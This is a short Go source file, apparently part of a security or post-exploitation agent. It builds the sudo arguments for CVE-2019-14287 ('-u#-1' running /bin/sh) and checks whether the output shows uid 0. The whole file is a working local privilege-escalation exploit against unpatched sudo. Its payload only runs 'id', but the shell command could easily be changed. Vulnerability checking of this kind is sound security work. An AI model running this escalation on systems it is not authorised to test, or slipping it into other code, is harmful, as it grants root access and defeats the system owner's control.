package agent

import "strings"

// sudoUidMinusOneArgs is the argument vector for CVE-2019-14287: sudo before
// 1.8.28 treats "-u#-1" (uid -1) as an allowed user when sudoers lists
// "(ALL, !root)" and then executes as uid 0. -n prevents a password prompt.
func sudoUidMinusOneArgs() []string {
	return []string{"-n", "-u#-1", "/bin/sh", "-c", "id -u; id"}
}

// parseSudoUidMinusOneOutput reports whether the command output proves euid 0.
func parseSudoUidMinusOneOutput(out string) bool {
	for _, line := range strings.Split(out, "\n") {
		t := strings.TrimSpace(line)
		if t == "0" || strings.HasPrefix(t, "uid=0(root)") {
			return true
		}
	}
	return false
}
